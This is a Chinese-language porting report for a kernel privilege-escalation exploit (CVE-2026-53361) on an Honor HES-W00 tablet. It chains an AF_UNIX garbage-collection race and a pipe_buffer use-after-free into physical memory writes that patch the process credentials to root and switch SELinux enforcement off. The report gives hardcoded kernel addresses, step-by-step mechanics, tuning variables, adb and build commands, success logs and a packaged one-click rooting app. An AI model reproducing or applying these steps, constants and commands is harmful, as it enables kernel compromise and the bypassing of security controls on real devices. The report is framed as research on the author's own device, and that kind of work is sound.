# CVE-2026-53361 移植报告 — Honor HES-W00 / 6.12.81 (g890797cbdad4)

- 日期：2026-12-31
- 目标：Honor HES-W00 11.0.0.130（SP6C00E126R102P2），`6.12.81-android16-6-g890797cbdad4-abogki586174351-4k`（arm64，4K 页）
- 起点：`adb shell` / HesRoot 内置 shell 通道，uid 2000，`u:r:shell:s0`，SELinux Enforcing，干净 boot（kernelsu=0、`/system/bin/su` 不存在）
- 结果：**成功并已验证**。干净 boot 上从 uid 2000 提权到 `uid=0`（`CapEff/CapPrm/CapBnd=0x1ffffffffff`），随后完成管理器 handoff（物理写 `selinux_state.enforcing` 1→0 → `ko_patch` → 部署 `/data/adb/ksud`+模块+`su` 符号链接 → `finit_module(allow_shell=1)` → 恢复 enforcing=1 → `ksud install` → `su -c id` 返回 `uid=0(root)` / `u:r:ksu:s0`）。
- 集成：已作为 **HesRoot v1.6.0** 的 `53361` 链接入（`chain.sh` + `MainActivity` + 资产 + README），并通过 **App UI 全链实测**（`FLOW_RESULT=OK`，`✓ 内核已认出管理器 (me.weishu.kernelsu)`）。
- 源码：已推送到 https://github.com/cardkejm/HesRoot （`1d9f1dd` v1.6.0 链集成 + `c9c98e0` docs/cve53361 报告/源码）。

> 实验环境为自有/获授权设备；本链为内核内存利用，**不写分区、不解 BL**，重启即恢复。

---

## 1. 结论

kernelctf 公开的 CVE-2026-53361 通用利用链（AF_UNIX GC 竞态 → `pipe_buffer` UAF → 任意物理读写）可以移植到 Honor HES-W00 的 6.12.81 内核（g890797cbdad4）。本移植的核心工作：

1. 适配本机内核布局与符号：`alloc_pipe_info` / `pipe_resize_ring` / `prepare_creds` 调用点、`root_user`、`selinux_state`、`init_cred` 等链接地址（由泄漏的 KASLR slide 修正）；
2. 在 6.12.81 的 tracefs 上实现 cred 地址捕获（`kmem_cache_alloc` 事件无 `__data_loc name`，用 `call_site` 低 21 位 + `bytes_req=184/bytes_alloc=192` + pid 识别 `prepare_creds+0x2c`），**直接 patch 当前 cred**（8 个 id、cap_inheritable/permitted/effective/bset/ambient），无需物理内存扫描；
3. 修复 `enable_event` 的 soft-trigger 行为（`rss_stat` 才能把 `kmalloc`/`kmem_cache_alloc` 事件置为生效）：在 `tfs_begin()` 与 `capture_cred_addr()` 里主动 fault 新匿名页；
4. 修复 Step9 轮转的稳定性与失败处理（`STEP9_FRESH_MAX_PIPES=128`、失败不再 `_exit(1)`、**释放管道后的失败立即停车并停止本次开机重试**）；
5. 新增 `--handoff`：拿到 root 后用同一套物理写原语把 `selinux_state.enforcing` 1→0（固定物理地址 `0xca12ebd0`），执行 53362 同款 `ko_patch` → 部署 → `finit_module` → 恢复 enforcing=1，**同时适配 KernelSU 与 SukiSU Nova 两种后端**（App 按所选管理器把模板/ksud/syms 部署成通用文件名，C 代码与后端无关）。

**实测统计（干净 boot，uid 2000 起点）**

| 场景 | boot_id | 结果 |
| --- | --- | --- |
| CLI exploit-only（p10p `--no-park`） | `bd4ddd45-32fa-4bfb-86b3-7c7437a55dd9` | ✅ `[ROOT]`，2 个 keepalive 进程 `/proc/status` Uid=0 / CapEff=0x1ffffffffff |
| CLI `--stage=1`（仅 selinux 物理写+恢复） | `754292b5-1c93-4ca5-94d9-2d5f395f0aad` | ✅ enforcing 1→0→1，sysfs 0→1，0 panic |
| CLI `--handoff` 全链（p13） | `06834fb7-37ea-441a-8a0e-f76fc3384805` | ✅ `KSU_LIVE`、`kernelsu` Live、`su -c id` uid=0（`u:r:ksu:s0`）、Enforcing |
| App UI v1.6.0 首次（p13） | `76e9ddef-326a-4031-9a3b-e4453cab3574` | ⚠ Step9 轮转未命中 → 安全失败：`chain lost` → `cve53361.done` → App 显示 `FLOW_RESULT=REBOOT_REQUIRED`，**未 panic** |
| App UI v1.6.0 第二次（p13） | `258dc086-6276-4eab-974b-d69807eaf796` | ✅ 全链成功：`FLOW_RESULT=OK`、`su` uid=0、管理器已识别 |

成功日志：`app_run2_success.log` / `full_handoff_run1.log`；独立证据：`app_success_evidence.txt` / `verify_53361_boot.out`；App 截图：`E:\解锁\shots\hesroot_v160_ui_success.png`。

---

## 2. 目标与起点

- 设备：Honor HES-W00（WIN Pad），Android 16 / 11.0.0.130，`ro.build.type=user`、`ro.debuggable=0`。
- 内核：`6.12.81-android16-6-g890797cbdad4-abogki586174351-4k`，39-bit VA，4K 页，`CONFIG_STRICT_KERNEL_RWX=y`，`CONFIG_SLAB_FREELIST_RANDOM=y`，`CONFIG_LSM="landlock,lockdown,yama,loadpin,safesetid,selinux,smack,tomoyo,apparmor,ipe,bpf"`（实际激活：`capability,landlock,safesetid,selinux,bpf`），cmdline 含 `cgroup.memory=nokmem`（因此 `GFP_KERNEL_ACCOUNT` 仍落入普通 `kmalloc-192`，slabinfo 中无 `kmalloc-cg-192`）。
- 起点环境：干净 boot，uid 2000(shell)、`u:r:shell:s0`、SELinux Enforcing、`kernelsu=0`、`/system/bin/su` 不存在。
- 触发设备重启/panic 时 `adb` 会掉线，重启后 `/proc/sys/kernel/random/boot_id` 变化；本报告中每次实测都记录了 boot_id。

---

## 3. 利用链机制（本机适配后）

### 3.1 根因与总体思路

- 根因：AF_UNIX GC 的 `gc_in_progress` 失步 + `MSG_PEEK`/`scm_fp_list` 竞态，GC 释放了含受害管道文件引用的 `scm_fp_list`，使 `scm_pipes` 的 `f_count` 少算（undercount → `[REF] leaked=N`）。
- 结果：GC 之后关闭/释放受害管道时，`struct file`、`pipe_inode_info`（kmalloc-192）与 order-2 的 `pipe->bufs` 页被提前释放，而别名 fd 仍指向它们（UAF）。
- 利用：把释放的 order-2 `pipe_buffers` 页依次用 skb fragment、KRW 管道的 `pipe_buffers` 回收，再把一个 unix socket 的 fragment 页与 `pipe_buffer` 数组互相映射，从而用 `pipe_read/write` 实现**任意物理页读写**（读/写 `struct page` 对应的物理页）。最后用 tracefs 捕获当前 cred 的 direct-map 地址并直接改 cred；再物理写 `selinux_state` 并完成管理器 handoff。

### 3.2 Step 1–14（与本机实现对应）

| Step | 内容 | 关键输出/阈值 |
| --- | --- | --- |
| 1 | 准备大量 dummy/scm 管道，tracefs `kmalloc` 泄漏 `alloc_pipe_info` 的 `call_site`，得 KASLR slide | `[LEAK] pipe_addr=0x... alloc_cs=0x... slide=0x... ev=753~777` |
| 2 | 触发 AF_UNIX GC 失步竞态：`gc_in_progress` 冻结、`MSG_PEEK` 在 GC 遍历中关接收端，拿到 undercount 的 fds | `[SYNC] peek n=251 ns=... round=3..6`、`[SYNC] purged=1`、`[REF] senders=7 leaked=1` |
| 3 | 用 live `pipe_inode_info` 填满 kmalloc-192 槽位 | `[STEP3] full` |
| 4 | 把受害管道 `F_SETPIPE_SZ` 扩到 1MB（order-2 `pipe->bufs`），tracefs 泄漏其地址 | `[LEAK] bufs=0x... resize_cs=... slide=... ev=2` |
| 5 | 布置 unix socket 以 order-2 页喷射 | `[STEP5] sockets` |
| 6 | 创建 KRW 管道 | `[STEP6] krw pipe` |
| 7 | 关闭受害管道 read/write → 提前释放 `struct file`/`pipe_inode_info`/`bufs` | `free_pipe_buffers()`；之后 `g_park_on_fail=1` |
| 8 | 用 skb fragment 回收 order-2 `bufs` 页 | `write(spray_svs, spray_page, 16KB)` |
| 9 | 轮转 fresh pipes 回收被释放的 `pipe_inode_info` 槽位；helper 的 `add_key`（`kvmalloc(192)`）用 fake `pipe_inode_info` 覆盖，随后 `F_SETPIPE_SZ` 触发 `kfree(pipe->bufs)`（即 skb fragment 页） | `[STEP9] rot=N first_gsz=1048576 found_gsz=65536 sets=1 hit=1 ... helper_rc=0` |
| 10 | 用 KRW 管道扩 ring 回收刚释放的 order-2 页 | `reclaim_skb_fragment_with_pipe_buffers` |
| 11 | 往 KRW 管道写 1 字节，生成一个真实 `pipe_buffer` 作为泄漏样本 | `fill_pipe_buffers` |
| 12 | `MSG_PEEK` 扫描 spray sockets，找到被 KRW pipe_buffers 覆盖的 socket，泄漏 `leaked_page`(struct page) 与 `leaked_ops`(anon_pipe_buf_ops) | `[LEAK] page=0xfffffffee0... ops=0x...c988` |
| 13 | 解析 vmemmap 基址；用 `kmem_cache_alloc` tracefs 事件捕获当前 cred（`prepare_creds+0x2c`，`bytes_req=184/bytes_alloc=192`，匹配本 pid），`read_phys_pfn` 校验 `usage/ids=2000×8`，`write_phys_pfn` 写 88 字节 cred patch | `[CRED] captured current cred va=...`、`[CRED] cred patch done: uid=0 euid=0 gid=0`、`capget effective=0x000001ffffffffff` |
| 14 | 打印 `[ROOT]`，fork 2 个 root keepalive 子进程持有 undercounted fd；`--handoff` 时执行管理器 handoff 后主子进程 exit(0)，父进程返回 0 | `[ROOT] uid=0 euid=0 gid=0`、`[MAIN] attempt child exited 0 (root chain complete)` |

### 3.3 关键常量（本机）

| 名称 | 值 | 用途 |
| --- | --- | --- |
| `LINK_TEXT` | `0xffffffc080000000` | 内核镜像链接基址 |
| `LINK_ALLOC_PIPE_INFO_CS` | `0xffffffc0802b7ed0` | Step1 slide 泄漏基准 |
| `LINK_PIPE_RESIZE_RING_CS` | `0xffffffc080752df8` | Step4 bufs 泄漏基准 |
| `LINK_PREPARE_CREDS_CS` | `0xffffffc08012b360`（`prepare_creds+0x2c`） | Step13 cred 捕获匹配 |
| `LINK_ROOT_USER` | `0xffffffc0826a2388` | fake `pipe_inode_info.user`（`account_pipe_buffers` 用） |
| `LINK_SELINUX_STATE` | `0xffffffc08292ebd0` | `selinux_state`（`enforcing@0x0`, `initialized@0x1`, `policycap[9]@0x2`） |
| `HES_KERNEL_PHYS_BASE` | `0xc7800000` | 实测 3 个 boot 固定（`rt_text - kimage_voffset`） |
| `selinux_state` 物理地址 | `0xca12ebd0` = pfn `0xca12e` + off `0xbd0` | 物理写 enforcing 用 |
| `HES_PAGE_OFFSET` / `HES_MEMSTART_ADDR` | `0xffffff8000000000` / `0x80000000` | direct-map 地址 ↔ pfn 换算 |
| `CS_LOW_MASK` | `0x1fffff` | tracefs call_site 低 21 位 |
| `struct page` / `pipe_buffer` | `0x40` / `0x28`（page@0 offset@8 len@12 ops@16 flags@24） | 伪造 pipe_buffer |
| `STEP9_FRESH_MAX_PIPES` | `128` | Step9 轮转上限（不要加大到 1024：file 槽位被 fresh pipe file 复用的假阳性会让 helper 自指 waitqueue 失效并 panic） |

`phys_base` 实测（kprobe 读 `kimage_voffset` + `commit_creds` 运行时地址算 slide）：

| boot_id | slide | kimage_voffset | phys_base | selinux_state phys |
| --- | --- | --- | --- | --- |
| `7eb70804-…` | `0x1589800000` | `0xffffffd542000000` | `0xc7800000` | `0xca12ebd0` |
| `b618b8a0-…` | `0x1fb6200000` | `0xffffffdf6ea00000` | `0xc7800000` | `0xca12ebd0` |
| `8e5c03ac-…`（第 3 次复测） | `0x1f1d800000` | `0xffffffded6000000` | `0xc7800000` | `0xca12ebd0` |
| `754292b5` / `06834fb7` / `258dc086` 等后续 boot | `0x279dc00000` / `0x2eab800000` / `0x27dfc00000` | （未 kprobe，直接物理写验证） | — | 写 `0xca12ebd0` 成功切换 enforcing 并恢复 |

> 因为 text 与 data 共享同一 KASLR slide，`selinux_state` 的物理地址与 slide 无关：`0xc7800000 + (0xffffffc08292ebd0 - 0xffffffc080000000) = 0xca12ebd0`。arm64 的 `mark_linear_text_alias_ro()` 只把 `[_stext, __init_begin)` 的线性映射设为只读，`selinux_state` 位于 `.data`（`_data` 在 `__init_end` 之后），线性映射可写，因此物理写有效。

### 3.4 管理器 handoff（`--handoff`）

在 Step 14 的 root 子进程中（已 uid=0、全 caps、SELinux 仍 Enforcing、仍处于 `u:r:shell:s0`）：

1. 校验 `uname().release` 必须等于 `HES_KERNEL_RELEASE`；校验 slide 为 2MB 对齐且 `< 0x4000000000`，否则拒绝 patch 模块；
2. `selinux_phys_set(ctx, 0)`：`read_phys_pfn(0xca12e)` 读整页，校验 `selinux_state` 字节 `01 01 01 01`（byte1=initialized=1），只写 byte0=0；读 `/sys/fs/selinux/enforce` 确认变为 0；
3. `run_kopatch(slide)`：fork/exec `/data/local/tmp/winpad-ksu/ko_patch ksu-template.ko ksu-patched.ko syms.txt <slide> <uname.release>`，日志 `/data/local/tmp/cve53361_kopatch.log`，要求输出含 `MISSING=0`；
4. 部署：`/data/adb`、`/data/adb/ksu/{lib,bin}`、`/data/adb/modules`；拷贝 patched ko → `/data/adb/ksu/lib/android16-6.12_kernelsu.ko`；`ksud` → `/data/adb/ksud.new` → rename `/data/adb/ksud`（0755）；`/data/adb/ksu/bin/su`、`/data/adb/ksu/bin/ksud` → `/data/adb/ksud` 符号链接；
5. `open(ko)` + `finit_module(fd, "allow_shell=1", 0)`；usleep 300ms 后读 `/proc/modules` 确认 `kernelsu` Live（失败再等 500ms 复查）；
6. 无论成功与否，`selinux_phys_set(ctx, 1)` 恢复 enforcing=1 并读 sysfs 确认 1；
7. 成功（live && enforce==1）打印 `[HANDOFF] result=KSU_LIVE` 并 `exit(0)`（父进程看到 `attempt child exited 0`）；失败设置 `REASON_CHAIN_LOST` 并 `raise(SIGSTOP)` 停车，父进程返回 1，由运行脚本写 `REBOOT_REQUIRED=1`。

后端无关性：App 的 `deploy()` 按所选管理器把 `kit/ksu/template-{ksu-332,sukisu}.ko`、`ksud-{ksu-332,sukisu}`、`syms-{ksu-332,sukisu}.txt` 部署为通用名 `ksu-template.ko` / `ksud` / `syms.txt`；C 代码只认通用名。`template-sukisu.ko` 同为 `kernelsu` LKM（大小 653664，含 `allow_shell`），`syms-sukisu.txt` 259 行与 KSU 242 行格式一致，`ksud-sukisu`（6.85MB）为 KernelSU 系 ksud。**本机已实测 KernelSU 3.3.2 全链（含管理器识别）；SukiSU Nova 走完全相同的通用路径，资产已做静态核对（同为 `kernelsu` LKM、`allow_shell`、ksud 系二进制、syms 259 行），但本轮多次尝试均在 exploit 的 Step9/后段未命中，未能到达 SukiSU handoff，故 SukiSU 后端标注为“代码路径已适配、未真机验证”。**

---

## 4. 移植修复历程（关键迭代）

| 版本 | 改动 | 结果/原因 |
| --- | --- | --- |
| p10l | Step9 轮转 1024 fresh pipes | 大规模假阳性：stale file 槽位被 fresh pipe file 复用，helper 自指 waitqueue 指针错，`F_SETPIPE_SZ` 内 `wake_up_interruptible` 遍历坏链表 panic |
| p10n | 轮转降回 128、去掉 shrink、Step9 失败 `park_alias_stale` | 减少假阳性；但 TFS 捕获仍偶发 `ev=0` |
| p10p | `tfs_begin()` 加 `tfs_rss_kick()`（fault 8 个新匿名页触发 `rss_stat`）；`capture_cred_addr()` 已含 16 页 fault；Step1 TFS 失败在 race 前安全退出重试；Step9 准备失败改为 parking | 6.12 的 `enable_event` 是 soft trigger：`kmalloc`/`kmem_cache_alloc` 事件要等 `rss_stat` 才真正生效；修复后 Step1/Step4/Step13 稳定捕获。干净 boot `bd4ddd45` 上完整 root（full16） |
| p11 | 新增 `--handoff`（物理写 selinux_state → ko_patch → 部署 → finit_module → 恢复） | 某次运行在 attempt 2 竞态阶段 panic（日志未 fsync 全 0，原因不可考）；随后加固日志 |
| p12 | 增加 `--stage=1/2/3`；`hes_sync()`（fflush+fsync(1)）写持久日志：`[REF]`、`[STEP12]`、`[ROOT]`、每个 `[HANDOFF]` 阶段、父进程各 attempt 结果；`[STEP6]` 曾加 fsync 后删除以免扰动 Step9 时序 | stage1（`754292b5`）验证 selinux 物理写 1→0→1 成功；stage2（`4643a71b`）暴露：2 次 undercount 后 Step9 轮转均未命中 → parked 重试，累积后第 6 次尝试在 `[REF]` 前 panic |
| **p13（最终）** | 释放管道（Step7）之后的所有失败（Step9 轮转失败、resize miss、alias 被复用）改为 `park_step9_lost()` → `REASON_CHAIN_LOST`，父进程立即停止并要求重启；**不再在已释放管道的 boot 上重试**。移除 `[STEP6]` fsync | 干净 boot 上 CLI 全链成功（`06834fb7`：`KSU_LIVE` + `su` uid=0）与 App UI 全链成功（`258dc086`）；轮转未命中时安全失败（`76e9ddef`：`REBOOT_REQUIRED`，0 panic） |

**Step9 轮转细节（为什么是概率的）**：Step7 释放了 `pipe_inode_info`（184B → `kmalloc-192`；`cgroup.memory=nokmem` 下 `GFP_KERNEL_ACCOUNT` 仍用普通 kmalloc-192）、`struct file`（216B → `filp` 槽）与 order-2 `bufs` 页。Step9 用 `pipe()` 轮转，直到 `fcntl(alias_fd, F_GETPIPE_SZ)` 返回不再是 1MB（`256*4096`）而是 fresh pipe 的 65536，说明 fresh pipe 的 `pipe_inode_info` 占到了被释放的槽位；随后关闭该 fresh pipe 把它释放到 CPU0 freelist 头，再由 helper 的 `add_key("user", ..., 192)` 里 `kvmalloc(192)`（与 `pipe_inode_info` 同 kmalloc-192）占位并写入 fake `pipe_inode_info`（`max_usage=300`、`ring_size=256`、`bufs=g_uaf_bufs_addr`、`user=root_user`、waitqueue 自指 `g_uaf_pipe_addr+0x38/0x50`）。父进程看到 `max_usage==300*PAGE_SIZE` 后 `F_SETPIPE_SZ` → `pipe_resize_ring` 里 `kfree(pipe->bufs)` 释放 skb fragment 页。由于 SLUB `SLAB_FREELIST_RANDOM` + CPU partial，被释放的槽位可能深埋在 freelist 中：实测命中时 `rot` 为 1、6、7、70；也可能 128 个 fresh pipe 都未命中（此时安全失败需重启）。此外 fresh pipe 的 `struct file` 也可能先占到 stale file 槽位，造成假阳性（故上限保持 128，且历史上 1024 会 panic）。

---

## 5. 实测记录（证据文件）

| 文件 | 说明 |
| --- | --- |
| `final_clean_boot_53361_ROOT.log`（= `full16_host.log`） | 干净 boot `bd4ddd45` 上 p10p `--no-park` 完整 root 日志（7016B，SHA-256 `7cfa9b26…`） |
| `final_clean_boot_53361_ROOT_proc_evidence.txt` | 同 boot 的 2 个 root keepalive `/proc/status`（Uid 0 / CapEff 0x1ffffffffff）（1010B） |
| `stage1_run.log` | `754292b5`：`--stage=1` selinux 物理写 1→0→1，sysfs 0→1 |
| `full_handoff_run1.log` / `full_handoff_run1_kopatch.log` | `06834fb7`：CLI `--handoff` 全链成功（`KOPATCH_OUT: PATCHED=242 MISSING=0`、`FINIT rc=0`、`MODULE_LIVE=1`、`ENFORCE_RESTORED=1`、`KSU_LIVE`） |
| `verify_53361_boot.out` | 同 boot：`ksud install` RC=0、`su -c` uid=0 / `u:r:ksu:s0` / CapEff / `ksud 3.3.2`、`kernelsu=1`、Enforcing、root keepalive /proc 状态 |
| `app_run1_rotation_fail.log` | `76e9ddef`：App UI 运行；8 次 no-undercount 后 undercount，但 `[STEP9] rotation failed n=128` → `post-free failure` → `chain lost` → `cve53361.done=REBOOT_REQUIRED=1`；未 panic |
| `app_run2_success.log` / `app_run2_success_kopatch.log` | `258dc086`：App UI 运行（8 次 no-undercount 后 undercount，`rot=6` 命中）→ root → handoff `KSU_LIVE` → `FLOW_RESULT=OK` |
| `app_success_evidence.txt` | 同 boot 独立证据：kernelsu Live、Enforcing、2 个 root keepalive（11697/11698）、`su -c` uid=0、shell 仍 uid 2000 |
| `stage2_run.log` | `4643a71b`：p12 的失败诊断（2 次轮转失败重试后第 6 次竞态 panic）→ 促使 p13 改成 post-free 失败即停 |
| `sukisu_attempt3.log` / `sukisu_attempt4.log` / `sukisu_attempt5.log` | SukiSU Nova 后端尝试（另 2 次未保留完整日志）：均在 Step9/后段未命中（`rotation failed n=128` ×3、`resize missed` ×1、`[REF] leaked=1` 后 Steps 3–13 崩溃 ×1），**未到达 handoff**；同时间段 KernelSU 对照 CLI 也出现轮转失败 → 属概率/时序波动而非 SukiSU 特有。SukiSU 后端 handoff 未在真机走通一次 |
| `E:\解锁\shots\hesroot_v160_ui_success.png` | App UI 成功截图（含 `✓ 内核已认出管理器`） |
| `E:\解锁\shots\hesroot_v160_ui9_fail.png` | App UI 安全失败截图（`FLOW_RESULT=REBOOT_REQUIRED`） |

日志中的 `app_run2_success.log` 关键片段：

```
[REF] senders=7 leaked=1
[STEP9] rot=6 first_gsz=1048576 found_gsz=65536 sets=1 hit=1 rc=1048576 errno=0 probes=12 foreign=0 first_hit_ns=4427 dt_ns=10729 helper_rc=0 helper_errno=0
[CRED] captured current cred va=0xffffff881213b900
[CRED] cred patch done: uid=0 euid=0 gid=0
[ROOT] uid=0 euid=0 gid=0
[HANDOFF] selinux_state pfn=0xca12e off=0xbd0 read=01 01 01 01
[HANDOFF] selinux_state enforcing 1->0 (sysfs=0)
[HANDOFF] KOPATCH_OUT: PATCHED=242 MISSING=0 VERMAGIC=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k SMP preempt mod_unload modversions aarch64
[HANDOFF] DEPLOY_KO rc=0 errno=0
[HANDOFF] DEPLOY_KSUD rc=0 errno=2
[HANDOFF] FINIT rc=0 errno=0 (No error information)
[HANDOFF] MODULE_LIVE=1
[HANDOFF] ENFORCE_RESTORED=1 (sysfs=1)
[HANDOFF] result=KSU_LIVE
[MAIN] attempt child exited 0 (root chain complete)
```

`app_success_evidence.txt` 关键内容：

```
boot_id: 258dc086-6276-4eab-974b-d69807eaf796
kernelsu 253952 0 - Live 0x0000000000000000 (O)
Enforcing
11697     1 Ss    root         exp53361
11698     1 Ss    root         exp53361
su: uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0
    Uid: 0 0 0 0   Gid: 0 0 0 0
    CapPrm/CapEff/CapBnd: 000001ffffffffff
    u:r:ksu:s0   ksud 3.3.2 (uapi: 7)
shell: uid=2000(shell) ... context=u:r:shell:s0
```

---

## 6. 复现步骤

### 6.1 直接 CLI（adb / shell uid 2000）

```sh
# 1) 准备通用后端（App 会自动部署；手工时取 kit/ksu 下所选后端的三个文件）
#    /data/local/tmp/winpad-ksu/{ksu-template.ko,ko_patch,ksud,syms.txt}
# 2) 推送本链（研究目录）
adb push exp53361 /data/local/tmp/winpad-hb/cve53361/exp53361
adb push cve53361-run.sh /data/local/tmp/winpad-hb/cve53361/cve53361-run.sh
adb push cve53361-run.sh /data/local/tmp/  # 可选：直接运行
adb shell 'chmod 755 /data/local/tmp/winpad-hb/cve53361/* /data/local/tmp/cve53361-run.sh'
# 3) 干净 boot 上运行（uid2000）
adb shell 'sh /data/local/tmp/cve53361-run.sh me.weishu.kernelsu ksu'
```

或通过 HesRoot：装 `HesRoot-v1.6.0.apk` → 启动内置 shell 服务（`adb shell sh /sdcard/Android/data/com.hesroot.winpad/files/start.sh`）→ 展开「更多方案」→ 选 **CVE-2026-53361** → 选管理器（KernelSU 3.3.2 / SukiSU Nova 3.0.0）→ 一键提权 → 确认。

### 6.2 编译

```sh
# 需要 zig 0.17.x（zig c++，无需 NDK）；见 build.sh
zig c++ -target aarch64-linux-musl -static -O2 -pthread -o exp53361 exp53361_hes.cc
```

### 6.3 运行环境变量（`cve53361-run.sh` 内置）

```
UNX_SYNC_RACE=1 UNX_UNDER_EOF=1 UNX_DUMMY=5000 UNX_SWEEP_MB=64
UNX_SPRAY_CPUS=0,2,3,4,5,6,7 UNX_SPRAY_PAIRS=8 UNX_SPRAY_PAUSE=10000
UNX_SPRAY_DUR=60000000 UNX_SYNC_BURST_N=60000 UNX_SYNC_BURST_AT=600000
UNX_SYNC_BURST_OFF=3000 UNX_SYNC_BURST_RECV_DELAY=30000
UNX_SYNC_SPRAY_AT=600000 UNX_MAX_ATTEMPTS=300 UNX_TRACE_CPU=3
```

参数说明（关键）：`UNX_SYNC_BURST_OFF=3000`（从 10000 降到 3000 是命中关键）、`UNX_SYNC_BURST_AT=600000`、`UNX_MAX_ATTEMPTS=300`（未命中 undercount 的尝试自动重试；每次约数秒~20s，实测最多 8 次 no-undercount 后命中）、`UNX_TRACE_CPU=3`。

---

## 7. 产物清单与哈希

| 文件 | 大小 (B) | SHA-256 |
| --- | --- | --- |
| `exp53361`（= `exp53361_p13`，最终二进制，含 `--handoff`/`--stage`） | 2111536 | `8b8424edaba5ce9ade9ef420596d1a89b3faf4ddef970e2ffbc9821b488ace67` |
| `exp53361_hes.cc`（最终源码） | 203697 | `8d93352cfdada0929ec73992283ca280ff35585173aba630bb564f5b39609e19` |
| `cve53361-run.sh`（管理器版运行脚本） | 5875 | `29ed9dbbf0216c1a5c4ebe254607a8f5c29f84989ceeb01e841e5b13e5bb8210` |
| `exp53361_p10p`（无 handoff 的历史成功二进制，full16 用） | 2085208 | `c2b2dda99a29ad62a9238c3b5546a10c5a5186124b5b3d54b2a775c73267cc35` |
| `full_handoff_run1.log` | 5126 | `dae220c4785efbf4d93460ea3d8c9b1a17d211b9fa924919ad39f8b741d40c80` |
| `app_run2_success.log` | 10757 | `d8de84520d8a7a6e990983ff80ec5647b94ccf58f53343c3db1b2e62ef5d7916` |
| `app_run2_success_kopatch.log` | 127 | `ab1c36c65b3c2464c50d92c0763a86951f01ea8cad207c17707bb00f54f0f38c` |
| `app_run1_rotation_fail.log` | 6484 | `075ebb8c87889c2aa2469eb59765acf860a50e1706b1dadda79bc93c11955cab` |
| `app_success_evidence.txt` | 1096 | `0d09bae415365ad32517c8883f99e3c5a4c01264795094cd37e8fed3f7dbf4c1` |
| `verify_53361_boot.out` | 1359 | `7e60e95335ff14d3513003b0764fe922cd719d7086f820821bdd19598ad61d18` |
| `stage1_run.log` | 4230 | `1080f7f7225dd2febb2690bc9ea72bf9f3327381c5b064e149a031080fa717bb` |
| `final_clean_boot_53361_ROOT.log` | 7016 | `7cfa9b26e3919c305dfd7c9f88fc61782547a4fe1f2fbb7e60d872fddd12cf4e` |
| `final_clean_boot_53361_ROOT_proc_evidence.txt` | 1010 | `92c2d8efbadaca6cabc2ef486ea8fbe53466fc78972e508713e4562e925b19b0` |

其它源码/研究文件：`exp53361_hes_p10n.cc`、`exp53361_hes_p10l.cc`、`kp_*.sh`、`diag_*.sh`、`probe_cred4/5/6`、`run_handoff_test.sh`、`verify_53361_boot.sh`、`app_success_evidence.sh` 等。

### 交付物（桌面）

- `C:\Users\Administrator\Desktop\HesRoot-v1.6.0.apk`（49,918,331 B，SHA-256 `48bcd29d5e8e190618e5e31b923c4d98d337b5ca94d1e90de35ef0bc7751f83f`，versionCode 21 / versionName 1.6.0）
- `C:\Users\Administrator\Desktop\HesRoot-src-v1.6.0.zip`（52,115,318 B；HesRoot 全量源码 + docs/cve53361 + 本报告 + 证据）
- `C:\Users\Administrator\Desktop\CVE-2026-53361-port-v1.6.0.zip`（2,194,286 B；exploit 源码/二进制/runner/日志/证据/截图）
- `C:\Users\Administrator\Desktop\CVE-2026-53361-移植报告.md`（本文件副本）
- `C:\Users\Administrator\Desktop\HesRoot-v1.6.0-使用说明.txt`
- `C:\Users\Administrator\Desktop\SHA256SUMS-HesRoot-v1.6.0.txt`（以上文件 SHA-256）
- 同一份 APK/源码包也在 `E:\解锁\dist\`。
- GitHub：`cardkejm/HesRoot` `main` 分支 commit `1d9f1dd`（v1.6.0 链集成）与 `c9c98e0`（docs/cve53361 报告+exploit 源码+成功截图）。

---

## 8. 已知限制与安全事项

1. **Step9 轮转是概率性的**：实测 undercount 后 4/5 次轮转命中（rot=1/6/7/70），1 次 128 次 fresh pipe 未命中。未命中时本链**安全失败**（park + `REBOOT_REQUIRED=1`），不会 panic；但本次开机不能重试，必须重启。`cve53361-run.sh`/`chain.sh` 已对此给出提示并写 `cve53361.done`。
2. **不要在同一 boot 上重复尝试已释放管道的失败**：这是阶段 p12 的 panic 教训；p13 已改成 Step7 之后失败即停。未命中（no undercount）的尝试仍会自动重试。
3. **keepalive 进程**：成功后保留 2 个 root 子进程（持有 undercount 的 fd），这是利用稳定性的要求；**不要强杀它们**，重启即清理。`ps -A | grep exp53361` 可见。root 能力仅在本次开机有效。
4. **不要执行 `ksud unload`**；重启后恢复干净状态。
5. **仅适配精确内核** `6.12.81-android16-6-g890797cbdad4-abogki586174351-4k`（硬编码链接地址与 `phys_base`）；`chain.sh` 会校验完整 `uname -r`，其他内核拒绝执行。
6. `selinux_state.enforcing` 仅临时物理写为 0，随后恢复为 1 并校验；不写分区。
7. **SukiSU Nova 未单独真机实测**（见 3.4）；KernelSU 3.3.2 已全链实测并通过管理器识别。
8. 若在同一次开机中先跑过其他链（kernelsu 已加载/Enforcing 非 1），本链会拒绝执行，请先重启到干净 boot。
9. **偶发 panic 的可能性**：即使 undercount 已命中，Steps 3–13 的竞态后内存状态仍可能不稳定。p13 实测 6 次 undercount 尝试中：4 次成功、1 次安全失败（轮转未命中）、1 次在 Steps 3–13 阶段掉线重启（`1341e93a`，SukiSU 测试期间，与后端无关）。这属于该利用链本身的脆弱性；panic 会由设备自动重启恢复（本链不写分区）。p13 已把“释放管道后失败”改成停车+报错，避免了 p12 那种在同一 boot 反复重试导致的累积性 panic。
10. **SukiSU Nova 后端**：本轮未能在真机走到 handoff（exploit Step9 概率原因），因此“适配管理器”中仅 KernelSU 3.3.2 得到全链实测；SukiSU 的模板/ksud/syms 由 App 按后端映射为通用名，C 代码与后端无关，理论上同样可用，但使用 SukiSU 时请自行验证。

---

## 9. 致谢与参考

- kernelctf CVE-2026-53361 通用利用（`research/cve53361_src/kernelctf/exploit.md`）：AF_UNIX GC 竞态、`pipe_buffer` UAF、`add_key` fake `pipe_inode_info` 思路。
- CVE-2026-53362 移植（`research/cve53362_work/REPORT.md`）：ko_patch + 部署 + `finit_module` + `selinux_state` 物理写恢复的 handoff 流程。
- HesRoot 项目：`https://github.com/cardkejm/HesRoot`。